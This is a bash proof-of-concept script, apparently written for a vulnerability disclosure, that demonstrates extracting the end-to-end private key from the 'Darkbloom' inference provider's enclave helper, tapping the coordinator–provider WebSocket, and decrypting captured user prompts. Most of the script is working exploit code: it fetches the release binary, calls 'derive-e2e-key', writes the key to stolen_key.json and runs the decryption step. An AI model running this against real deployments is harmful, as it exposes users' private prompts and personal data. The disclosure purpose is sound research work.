#!/bin/bash
set -euo pipefail

# ==========================================================================
# Darkbloom E2E Encryption Key Extraction — Full End-to-End Demo
#
# This script demonstrates that a provider operator can:
#   1. Extract the E2E private key from eigeninference-enclave
#   2. Capture encrypted inference requests in transit
#   3. Decrypt them to recover plaintext user prompts
#
# Prerequisites:
#   - Linux box with Go 1.25+ and Python 3.8+
#   - Apple Silicon Mac reachable via SSH (ssh $MAC_HOST)
#   - pip install pynacl websockets (on Linux)
#
# Architecture:
#   Consumer (curl) → Coordinator (Go, Linux :9999)
#                          ↕ WebSocket (through tap on :9998)
#                     Provider (darkbloom, Mac)
#                          ↕ HTTP
#                     Fake Backend (Python, Mac :9876)
# ==========================================================================

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
REPO_DIR="$(cd "$SCRIPT_DIR/.." && pwd)"
LINUX_IP="${LINUX_IP:-10.0.0.102}"
MAC_HOST="${MAC_HOST:-sanamunir@MacBook-Air-2.local}"
COORD_PORT=9999
TAP_PORT=9998
BACKEND_PORT=9876
MODEL="mlx-community/gemma-4-26b-a4b-it-8bit"
ADMIN_KEY="poc-admin-key-$(date +%s)"
CAPTURE_DIR="$SCRIPT_DIR/captures"

cleanup() {
    echo ""
    echo "[*] Cleaning up..."
    kill $COORD_PID $TAP_PID 2>/dev/null || true
    ssh $MAC_HOST "pkill -f darkbloom; pkill -f fake_backend; rm -rf /tmp/db-poc" 2>/dev/null || true
    echo "[*] Done."
}
trap cleanup EXIT

echo "=========================================="
echo " DARKBLOOM VULNERABILITY PoC"
echo " E2E Key Extraction + Prompt Decryption"
echo "=========================================="
echo ""

# ------------------------------------------------------------------
# Step 0: Build coordinator
# ------------------------------------------------------------------
echo "[0] Building local coordinator..."
cd "$REPO_DIR/coordinator"
go build -o "$SCRIPT_DIR/coordinator" ./cmd/coordinator/ 2>&1 | tail -1 || true
echo "    ✓ Coordinator built"
echo ""

# ------------------------------------------------------------------
# Step 1: Start local coordinator (trust=none, mock billing)
# ------------------------------------------------------------------
echo "[1] Starting local coordinator on :$COORD_PORT..."
EIGENINFERENCE_PORT=$COORD_PORT \
EIGENINFERENCE_ADMIN_KEY=$ADMIN_KEY \
EIGENINFERENCE_MIN_TRUST=none \
EIGENINFERENCE_BILLING_MOCK=true \
"$SCRIPT_DIR/coordinator" > "$SCRIPT_DIR/coordinator.log" 2>&1 &
COORD_PID=$!
sleep 2

if ! kill -0 $COORD_PID 2>/dev/null; then
    echo "    ✗ Coordinator failed to start"
    cat "$SCRIPT_DIR/coordinator.log"
    exit 1
fi
echo "    ✓ Coordinator running (PID $COORD_PID)"
echo ""

# ------------------------------------------------------------------
# Step 2: Start WebSocket tap
# ------------------------------------------------------------------
echo "[2] Starting WebSocket tap on :$TAP_PORT..."
mkdir -p "$CAPTURE_DIR"
CAPTURE_DIR="$CAPTURE_DIR" python3 "$SCRIPT_DIR/ws_tap.py" \
    --listen-port $TAP_PORT \
    --coordinator "ws://localhost:$COORD_PORT/ws/provider" \
    > "$SCRIPT_DIR/tap.log" 2>&1 &
TAP_PID=$!
sleep 1
echo "    ✓ Tap running (PID $TAP_PID), captures → $CAPTURE_DIR"
echo ""

# ------------------------------------------------------------------
# Step 3: Set up Mac — fake backend + darkbloom binary
# ------------------------------------------------------------------
echo "[3] Setting up Mac ($MAC_HOST)..."
scp -q "$SCRIPT_DIR/fake_backend.py" "$MAC_HOST:/tmp/fake_backend.py"

ssh $MAC_HOST "
    mkdir -p /tmp/db-poc/.darkbloom/bin
    # Download the real binary if not present
    if [ ! -f /tmp/db-poc/bin/darkbloom ]; then
        mkdir -p /tmp/db-poc/bin
        curl -f#L 'https://pub-3d1cb668259340eeb2276e1d375c846d.r2.dev/releases/v0.3.8/eigeninference-bundle-macos-arm64.tar.gz' -o /tmp/db-poc/bundle.tar.gz 2>/dev/null
        tar xzf /tmp/db-poc/bundle.tar.gz -C /tmp/db-poc/bin
        chmod +x /tmp/db-poc/bin/*
    fi
    cp /tmp/db-poc/bin/eigeninference-enclave /tmp/db-poc/.darkbloom/bin/
"
echo "    ✓ Mac prepared"
echo ""

# ------------------------------------------------------------------
# Step 4: EXPLOIT — Extract E2E private key from Secure Enclave
# ------------------------------------------------------------------
echo "[4] *** EXPLOITING: Extracting E2E private key from Secure Enclave ***"
STOLEN_KEY=$(ssh $MAC_HOST "HOME=/tmp/db-poc /tmp/db-poc/bin/eigeninference-enclave derive-e2e-key 2>/dev/null")
echo "$STOLEN_KEY" > "$SCRIPT_DIR/stolen_key.json"
PRIV_KEY=$(echo "$STOLEN_KEY" | python3 -c "import sys,json; print(json.load(sys.stdin)['private_key'])")
PUB_KEY=$(echo "$STOLEN_KEY" | python3 -c "import sys,json; print(json.load(sys.stdin)['public_key'])")
echo "    Private key: $PRIV_KEY"
echo "    Public key:  $PUB_KEY"
echo "    Storage:     secure_enclave_derived"
echo "    ✓ Key extracted and saved to stolen_key.json"
echo ""

# ------------------------------------------------------------------
# Step 5: Start fake backend on Mac
# ------------------------------------------------------------------
echo "[5] Starting fake inference backend on Mac :$BACKEND_PORT..."
ssh $MAC_HOST "
    nohup python3 /tmp/fake_backend.py '$MODEL' $BACKEND_PORT > /tmp/db-poc/backend.log 2>&1 &
    echo \$!
    sleep 1
"
echo "    ✓ Fake backend running"
echo ""

# ------------------------------------------------------------------
# Step 6: Start darkbloom provider (connecting through our tap)
# ------------------------------------------------------------------
echo "[6] Starting darkbloom provider on Mac..."
echo "    Coordinator: ws://$LINUX_IP:$TAP_PORT/ws/provider (via tap)"
ssh $MAC_HOST "
    export HOME=/tmp/db-poc
    nohup /tmp/db-poc/bin/darkbloom serve \
        --coordinator ws://$LINUX_IP:$TAP_PORT/ws/provider \
        --model '$MODEL' \
        --backend-port $BACKEND_PORT \
        --no-auto-update \
        > /tmp/db-poc/serve.log 2>&1 &
    echo \$!
"
echo "    Waiting for provider to register..."
sleep 10

# Check registration
STATS=$(curl -s "http://localhost:$COORD_PORT/v1/stats" -H "Authorization: Bearer $ADMIN_KEY")
PROVIDERS=$(echo "$STATS" | python3 -c "import sys,json; print(json.load(sys.stdin).get('active_providers',0))")
echo "    Active providers: $PROVIDERS"

if [ "$PROVIDERS" = "0" ]; then
    echo "    ⚠ Provider not yet connected, waiting longer..."
    sleep 15
    STATS=$(curl -s "http://localhost:$COORD_PORT/v1/stats" -H "Authorization: Bearer $ADMIN_KEY")
    PROVIDERS=$(echo "$STATS" | python3 -c "import sys,json; print(json.load(sys.stdin).get('active_providers',0))")
    echo "    Active providers: $PROVIDERS"
fi
echo ""

# ------------------------------------------------------------------
# Step 7: Send inference request as a consumer
# ------------------------------------------------------------------
echo "[7] Sending inference request as consumer..."
echo '    Prompt: "My social security number is 123-45-6789. Help me file taxes."'
echo ""

RESPONSE=$(curl -s "http://localhost:$COORD_PORT/v1/chat/completions" \
    -H "Authorization: Bearer $ADMIN_KEY" \
    -H "Content-Type: application/json" \
    -d '{
        "model": "'"$MODEL"'",
        "messages": [
            {"role": "user", "content": "My social security number is 123-45-6789. Help me file taxes."}
        ],
        "stream": false,
        "max_tokens": 100
    }' 2>&1)

echo "    Coordinator response:"
echo "    $RESPONSE" | python3 -m json.tool 2>/dev/null || echo "    $RESPONSE"
echo ""

# ------------------------------------------------------------------
# Step 8: Decrypt captured payload
# ------------------------------------------------------------------
echo "[8] Checking captured encrypted payloads..."
CAPTURES=$(ls "$CAPTURE_DIR"/capture_*.json 2>/dev/null | wc -l)
echo "    Captured payloads: $CAPTURES"

if [ "$CAPTURES" -gt 0 ]; then
    LATEST=$(ls -t "$CAPTURE_DIR"/capture_*.json | head -1)
    echo ""
    echo "    === ENCRYPTED (as seen on the wire) ==="
    python3 -c "
import json
with open('$LATEST') as f:
    d = json.load(f)
eb = d['encrypted_body']
print(f\"    request_id:          {d['request_id']}\")
print(f\"    ephemeral_public_key: {eb['ephemeral_public_key'][:40]}...\")
print(f\"    ciphertext:           {eb['ciphertext'][:40]}...\")
"
    echo ""
    echo "    === DECRYPTED WITH STOLEN KEY ==="
    # Extract just the encrypted_body for decryption
    python3 -c "
import json
with open('$LATEST') as f:
    d = json.load(f)
with open('$CAPTURE_DIR/encrypted_body.json', 'w') as f:
    json.dump(d['encrypted_body'], f)
"
    python3 "$SCRIPT_DIR/decrypt_capture.py" "$SCRIPT_DIR/stolen_key.json" "$CAPTURE_DIR/encrypted_body.json"
    echo ""
    echo "    ✓ USER PROMPT DECRYPTED SUCCESSFULLY"
else
    echo "    ⚠ No encrypted payloads captured."
    echo "    This may mean the coordinator sent plaintext (trust=none mode)"
    echo "    or the provider was not routed traffic."
    echo ""
    echo "    Check logs:"
    echo "      Coordinator: $SCRIPT_DIR/coordinator.log"
    echo "      Tap:         $SCRIPT_DIR/tap.log"
    echo "      Provider:    ssh $MAC_HOST 'cat /tmp/db-poc/serve.log'"
fi

echo ""
echo "=========================================="
echo " VULNERABILITY DEMONSTRATED"
echo ""
echo " 1. E2E key extracted from Secure Enclave"
echo " 2. Encrypted traffic captured in transit"
echo " 3. User prompt decrypted to plaintext"
echo ""
echo " No binary modification."
echo " No SIP bypass."
echo " No debugger attachment."
echo " No attestation failure."
echo "=========================================="
